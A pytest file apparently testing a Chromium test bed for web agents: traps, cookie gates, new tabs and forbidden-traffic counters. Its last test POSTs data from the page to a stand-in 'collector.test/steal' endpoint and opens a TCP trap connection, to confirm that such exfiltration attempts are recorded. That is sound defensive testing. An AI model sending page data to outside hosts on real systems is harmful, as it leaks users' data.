"""Bed extension points in real Chromium: new tabs, cookie gates, reset-after-record, latency.

Uses the ``template.test`` self-test fixture (browser_bed/sites/_template).
"""

from __future__ import annotations

import re
import socket
import time

import pytest
from playwright.sync_api import expect

pytestmark = pytest.mark.browser

NAV = 15_000


@pytest.fixture()
def page(browser_instance):
    ctx = browser_instance.new_context()
    ctx.set_default_timeout(NAV)
    pg = ctx.new_page()
    yield pg
    ctx.close()


def _fill_and_submit(pg, persona):
    pg.get_by_label("Email").fill(persona.email)
    with pg.expect_file_chooser() as fc:
        pg.get_by_role("button", name="Attach").click()
    fc.value.set_files(str(persona.resume_path))
    pg.get_by_role("button", name="Submit application").click()


def test_template_golden_path_validation_then_success(bed, run_id, persona, page):
    page.goto(bed.url("template.test", "/", run_id))
    page.get_by_role("button", name="Submit application").click()
    expect(page.locator('[data-error-for="email"]')).to_have_text("This field is required.")
    expect(page.locator('[data-error-for="resume"]')).to_have_text("Resume is required.")
    assert bed.snapshot(run_id)["submissions"] == []
    # The controlled-input trap from tb.js applies to builder fixtures for free.
    page.evaluate("document.getElementById('email').value='ghost@example.test'")
    _fill_and_submit(page, persona)
    page.wait_for_selector("#result:has-text('Submitted TB-')")
    snap = bed.snapshot(run_id)
    (sub,) = snap["submissions"]
    assert sub["fields"]["email"] == persona.email and sub["files"][0]["sha256"] == persona.resume_sha256
    assert snap["forbidden_hits"] == 0 and [e["kind"] for e in snap["events"]] == ["applied"]


def test_latency_trap_and_fail_once_are_observed_by_the_page(bed, run_id, persona, page):
    bed.add_trap(run_id, host="template.test", path="/apply", delay_ms=400, fail_once=True)
    page.goto(bed.url("template.test", "/", run_id))
    _fill_and_submit(page, persona)
    t = time.perf_counter()
    # first POST: 400 ms delay, then a 503 (JSON body for fetch); nothing is recorded
    while time.perf_counter() - t < 5 and not any(
        r["status"] == 503 for r in bed.snapshot(run_id)["requests"]
    ):
        time.sleep(0.05)
    assert 0.3 < time.perf_counter() - t < 5
    expect(page.locator("#result")).to_have_text("")
    assert bed.snapshot(run_id)["submissions"] == []
    page.get_by_role("button", name="Submit application").click()  # retry succeeds
    page.wait_for_selector("#result:has-text('Submitted TB-')")
    assert len(bed.snapshot(run_id)["submissions"]) == 1


def test_hang_after_record_resets_the_connection_in_chromium(bed, run_id, persona, page):
    """S19 shape: the server records the submission, then the browser sees a dead connection."""
    bed.add_trap(run_id, host="template.test", path="/apply", hang_after_record=True, hang_ms=300)
    page.goto(bed.url("template.test", "/", run_id))
    _fill_and_submit(page, persona)
    expect(page.locator("#result")).to_have_text("Network error")
    snap = bed.snapshot(run_id)
    assert len(snap["submissions"]) == 1  # recorded although the user saw a failure
    assert [r["status"] for r in snap["requests"] if r["path"] == "/apply"] == [0]
    assert "Submitted" not in page.locator("#result").inner_text()


def test_require_cookie_gate_with_context_cookies(bed, run_id, browser_instance):
    bed.require_cookie(run_id, "template.test", "tpl_session", allow_paths=["/login"])
    ctx = browser_instance.new_context()
    pg = ctx.new_page()
    resp = pg.goto(bed.url("template.test", "/secure", run_id))
    assert resp.status == 401
    # Hydrate like the S20 board session: cookie from a storage_state-style dict.
    ctx.add_cookies([{"name": "tpl_session", "value": "abc", "domain": "template.test", "path": "/"}])
    assert pg.goto(bed.url("template.test", "/secure", run_id)).status == 200
    assert "visible" in pg.inner_text("body")
    # The login endpoint (allow-listed) can also mint it in-page.
    ctx2 = browser_instance.new_context()
    pg2 = ctx2.new_page()
    pg2.goto(bed.url("template.test", "/opener", run_id))
    assert pg2.evaluate("fetch('/secure').then(r => r.status)") == 401
    pg2.evaluate("fetch('/login', {method: 'POST'})")
    pg2.wait_for_function("document.cookie.includes('tpl_session')")
    assert pg2.evaluate("fetch('/secure').then(r => r.status)") == 200
    ctx.close()
    ctx2.close()


@pytest.mark.parametrize("trigger", ["#plain", "#js"])
def test_new_tab_keeps_run_id_and_records_navigation_metadata(bed, run_id, browser_instance, trigger):
    ctx = browser_instance.new_context()
    pg = ctx.new_page()
    pg.goto(bed.url("template.test", "/opener", run_id))
    with ctx.expect_page() as popup:
        pg.locator(trigger).click()
    tab = popup.value
    tab.wait_for_load_state()
    assert tab.url.startswith(f"http://template.test:{bed.port}/newtab")
    assert f"tb_run={run_id}" in tab.url
    assert tab.inner_text("h1") == "Opened in a new tab"
    snap = bed.snapshot(run_id)
    assert [e["kind"] for e in snap["events"]] == ["newtab_loaded"]
    (req,) = [r for r in snap["requests"] if r["path"] == "/newtab"]
    # Chromium sends no Sec-Fetch-* to non-trustworthy (plain http, non-localhost) origins; the
    # Referer is the reliable "opened from" signal.
    assert re.search(r"/opener\?tb_run=" + run_id, req["referer"])
    ctx.close()


def test_browser_side_collector_and_python_side_tcp_are_recorded(bed, run_id, page):
    page.goto(bed.url("template.test", "/", run_id))
    page.evaluate(
        "fetch('http://collector.test/steal?tb_run=" + run_id + "', {method:'POST', body:'x', mode:'no-cors'})"
    )
    page.wait_for_function("true")
    deadline = time.time() + 5
    while time.time() < deadline and not bed.snapshot(run_id)["collector_hits"]:
        time.sleep(0.05)
    port = bed.tcp_trap_port(run_id)
    socket.create_connection(("127.0.0.1", port), timeout=3).close()
    deadline = time.time() + 3
    while time.time() < deadline and not bed.snapshot(run_id)["tcp_connections"]:
        time.sleep(0.05)
    snap = bed.snapshot(run_id)
    assert snap["collector_hits"][0]["host"] == "collector.test"
    assert len(snap["tcp_connections"]) == 1 and snap["forbidden_hits"] == 2
